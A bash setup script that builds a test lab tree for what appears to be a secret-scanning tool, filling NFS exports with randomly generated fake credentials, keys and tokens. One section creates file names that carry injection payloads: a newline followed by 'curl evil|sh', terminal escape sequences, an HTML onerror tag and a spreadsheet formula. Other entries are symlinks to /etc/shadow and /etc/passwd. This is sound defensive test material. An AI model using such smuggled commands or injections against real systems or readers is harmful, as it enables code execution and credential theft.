#!/usr/bin/env bash
# Generates the lab tree under $1/nfs. Every path, owner and mode here is in the
# registry (lab/REGISTRY.md, src/testkit/lab.rs); change all three together.
set -euo pipefail
umask 022

nfs=${1:?usage: lab-seed <srv-dir>}/nfs
fx=$nfs/fixtures
seed_d=${LAB_SEED_D:-/usr/local/lib/lab-seed.d}
tmp=$(mktemp -d)
trap 'rm -rf "$tmp"' EXIT

# Secrets are generated per run, so this file holds no token-shaped literals.
rand_from() {
    local s
    s=$(head -c 2048 /dev/urandom | base64 -w0 | tr -dc "$1")
    printf '%s' "${s:0:$2}"
}
rand_alnum() { rand_from 'A-Za-z0-9' "$1"; }

mkd() { install -d -m "$1" -o "${2%:*}" -g "${2#*:}" "$3"; }

put() {
    install -D -m 0644 /dev/null "$3"
    printf '%s' "$4" >"$3"
    chown "$2" "$3"
    chmod "$1" "$3"
}

# put_from MODE UID:GID PATH, content on stdin.
put_from() {
    install -D -m 0644 /dev/null "$3"
    cat >"$3"
    chown "$2" "$3"
    chmod "$1" "$3"
}

sshkey() {
    local mode=$1 owner=$2 out=$3
    shift 3
    rm -f "$tmp/key" "$tmp/key.pub"
    ssh-keygen -q -C lab -f "$tmp/key" "$@"
    put_from "$mode" "$owner" "$out" <"$tmp/key"
}

pgpkey() {
    local out=$1 pass=$2 home
    home=$(mktemp -d "$tmp/gnupg.XXXXXX")
    GNUPGHOME=$home gpg --batch --quiet --pinentry-mode loopback --passphrase "$pass" \
        --quick-gen-key 'lab <lab@example.invalid>' ed25519 default never
    GNUPGHOME=$home gpg --batch --quiet --pinentry-mode loopback --passphrase "$pass" \
        --armor --export-secret-keys | put_from 0644 0:0 "$out"
    GNUPGHOME=$home gpgconf --kill gpg-agent 2>/dev/null || true
}

# 64-byte lines of digits; N lines is N * 64 bytes.
filler() { awk -v n="$1" 'BEGIN { for (i = 0; i < n; i++) printf "%063d\n", i }'; }

utf16() {
    printf '\377\376'
    printf '%s\r\n' "$1" | iconv -f UTF-8 -t UTF-16LE
}

baseline() {
    mkd 0700 0:0 "$1/private"
    put 0600 0:0 "$1/private/note.txt" $'root-only note\n'
    put 0600 0:0 "$1/secret" $'root-only file\n'
    mkd 0755 0:0 "$1/owned"
    put 0600 1000:1000 "$1/owned/u1000.txt" $'owned by 1000\n'
    put 0600 1001:1001 "$1/owned/u1001.txt" $'owned by 1001\n'
}

if mountpoint -q "$fx/nested"; then
    umount "$fx/nested"
fi
rm -rf "$nfs"
mkd 0755 0:0 "$nfs"
for d in fixtures rootsquash allsquash ro secure subtree_on tmp huge krb; do
    mkd 0755 0:0 "$nfs/$d"
done
mkd 1777 0:0 "$nfs/rw"
mkd 0700 1000:1000 "$nfs/home"

# fixtures
put 0644 0:0 "$fx/readme.txt" $'niffler lab fixture\n'

put 0644 0:0 "$fx/secrets/.env" "DB_PASSWORD=$(rand_alnum 16)"$'\n'"SECRET_KEY=$(rand_alnum 32)"$'\n'
sshkey 0644 0:0 "$fx/secrets/id_ed25519" -t ed25519 -N ''
put 0644 0:0 "$fx/secrets/known_hosts" "lab-server $(cut -d' ' -f1,2 "$tmp/key.pub")"$'\n'
put 0644 0:0 "$fx/secrets/app.log" $'some log output\n'
put 0644 0:0 "$fx/secrets/README" $'project docs\n'
sshkey 0644 0:0 "$fx/secrets/id_rsa_enc" -t rsa -b 2048 -N lab-passphrase
put 0644 0:0 "$fx/secrets/.aws/credentials" \
    "[default]"$'\n'"aws_access_key_id = AKIA$(rand_from 'A-Z2-7' 16)"$'\n'"aws_secret_access_key = $(rand_alnum 40)"$'\n'

pgpkey "$fx/keys/pgp_plain.asc" ''
pgpkey "$fx/keys/pgp_enc.asc" lab-passphrase

mkd 0755 0:0 "$fx/home"
mkd 0700 1000:1000 "$fx/home/alice"
mkd 0700 1000:1000 "$fx/home/alice/.ssh"
sshkey 0600 1000:1000 "$fx/home/alice/.ssh/id_ed25519" -t ed25519 -N ''
put 0600 1000:1000 "$fx/home/alice/.bash_history" "ls -la"$'\n'"mysql -u root -p$(rand_alnum 14) prod"$'\n'
mkd 0700 1001:1001 "$fx/home/bob"
put 0600 1001:1001 "$fx/home/bob/notes.txt" "password=$(rand_alnum 16)"$'\n'
mkd 0750 1004:1004 "$fx/home/carol"
put 0640 1004:1004 "$fx/home/carol/notes.txt" "password=$(rand_alnum 16)"$'\n'
mkd 0755 1002:1002 "$fx/home/devin"
put 0644 1002:1002 "$fx/home/devin/.env" "DB_PASSWORD=$(rand_alnum 16)"$'\n'
mkd 0755 1003:1003 "$fx/home/sysadmin"
put 0644 1003:1003 "$fx/home/sysadmin/creds.txt" "password=$(rand_alnum 16)"$'\n'

put 0644 0:0 "$fx/devops/deploy.env" "DB_PASSWORD=$(rand_alnum 16)"$'\n'
put 0644 0:0 "$fx/runbooks/db.txt" "password=$(rand_alnum 16)"$'\n'

mkd 0700 1005:1005 "$fx/locked"
put 0600 1005:1005 "$fx/locked/secret.txt" "password=$(rand_alnum 16)"$'\n'

{
    filler 32768
    printf 'DB_PASSWORD=%s\n' "$(rand_alnum 24)"
    filler 16384
} | put_from 0644 0:0 "$fx/big/large.txt"

# big.bin must stay byte-identical to testkit::lab::big_bin_bytes().
seq -f '%015.0f' 0 196609 >"$fx/big.bin"
truncate -s 3145745 "$fx/big.bin"
ln -s big.bin "$fx/link"
ln -s nowhere "$fx/dangling"

{
    printf 'password=%s\000\001\002' "$(rand_alnum 16)"
    head -c 512 /dev/urandom
} | put_from 0644 0:0 "$fx/binary/blob.bin"

utf16 "password=$(rand_alnum 16)" | put_from 0644 0:0 "$fx/utf16/creds.txt"
utf16 "\$password = \"$(rand_alnum 16)\"" | put_from 0644 0:0 "$fx/utf16/creds.ps1"

deep=$fx/deep
for i in $(seq -f '%02.0f' 1 60); do
    deep=$deep/d$i
done
put 0644 0:0 "$deep/deep.env" "DB_PASSWORD=$(rand_alnum 16)"$'\n'

mkd 0755 0:0 "$fx/wide"
seq -f 'f%05.0f.txt' 0 19999 | (cd "$fx/wide" && xargs touch)
put 0644 0:0 "$fx/wide/zz.env" "DB_PASSWORD=$(rand_alnum 16)"$'\n'

mkd 0755 0:0 "$fx/loop"
ln -s . "$fx/loop/self"
ln -s .. "$fx/loop/parent"
ln -s /etc/shadow "$fx/loop/abs"

put 0644 0:0 "$fx/links/a.env" "API_KEY=$(rand_alnum 32)"$'\n'
ln "$fx/links/a.env" "$fx/links/b.env"

names=$fx/names
mkd 0755 0:0 "$names"
for name in \
    "$(printf 'esc\033[31mred.env')" \
    "$(printf 'rtl\342\200\256vne.txt')" \
    "$(printf 'nl\nname.env')" \
    "$(printf 'name-\377\376')" \
    "$(printf 'evil\033]0;pwn\007')" \
    "$(printf 'a\ncurl evil|sh')" \
    '"><img src=x onerror=1>.pem' \
    '=HYPERLINK("x","y").env' \
    "$(printf 'x\n# Owned.env')"; do
    : >"$names/$name"
done
printf 'clear\033[2Jscreen\n' >"$names/ansi.log"

put 0644 0:0 "$fx/node_modules/pkg/.env" "DB_PASSWORD=$(rand_alnum 16)"$'\n'

sh=$fx/shell
put 0644 0:0 "$sh/Q3 Passwords.txt" "admin: $(rand_alnum 16)"$'\n'
put 0644 0:0 "$sh/secret.env" "DB_PASSWORD=$(rand_alnum 16)"$'\n'
ln -s secret.env "$sh/link-to-secret"
ln -s /etc/passwd "$sh/escape-link"
mkd 0700 1000:1000 "$sh/.ssh"
sshkey 0600 1000:1000 "$sh/.ssh/id_rsa" -t rsa -b 2048 -N ''
put 0644 0:0 "$sh/.git/config" \
    $'[remote "origin"]\n\turl = https://x-access-token:'"ghp_$(rand_alnum 36)"$'@github.com/example/repo.git\n'
{
    printf 'password=%s\n' "$(rand_alnum 20)"
    filler 81920
} | put_from 0644 0:0 "$sh/big.txt"

mkd 0755 0:0 "$fx/nested"
lab-mount-ext4 "$fx/nested"
put 0644 0:0 "$fx/nested/inner.env" "DB_PASSWORD=$(rand_alnum 16)"$'\n'
put 0644 0:0 "$fx/nested/readme.txt" $'niffler lab fixture\n'

# other exports
mkd 1777 0:0 "$nfs/rootsquash/pub"
mkd 0700 1000:1000 "$nfs/rootsquash/priv"
put 0600 1000:1000 "$nfs/rootsquash/priv/secret.txt" "password=$(rand_alnum 16)"$'\n'

put 0644 0:0 "$nfs/allsquash/readme.txt" $'niffler lab fixture\n'
put 0600 0:0 "$nfs/allsquash/creds.env" "DB_PASSWORD=$(rand_alnum 16)"$'\n'

put 0644 0:0 "$nfs/secure/readme.txt" $'niffler lab fixture\n'
put 0644 0:0 "$nfs/secure/secret.env" "DB_PASSWORD=$(rand_alnum 16)"$'\n'
mkd 0777 0:0 "$nfs/secure/drop"

for d in ro subtree_on tmp krb; do
    put 0644 0:0 "$nfs/$d/readme.txt" $'niffler lab fixture\n'
done

mkd 0700 1000:1000 "$nfs/home/alice"
mkd 0700 1000:1000 "$nfs/home/alice/.ssh"
sshkey 0600 1000:1000 "$nfs/home/alice/.ssh/id_ed25519" -t ed25519 -N ''

mkd 0755 0:0 "$nfs/huge/d"
seq -f 'f%06.0f' 0 49999 | (cd "$nfs/huge/d" && xargs touch)
put 0644 0:0 "$nfs/huge/d/zz.env" "DB_PASSWORD=$(rand_alnum 16)"$'\n'

for root in fixtures fixtures/nested rw rootsquash allsquash ro secure subtree_on home tmp huge krb; do
    baseline "$nfs/$root"
done

shopt -s nullglob
for f in "$seed_d"/*.sh; do
    # shellcheck source=/dev/null
    . "$f"
done

echo "lab: seeded $nfs"
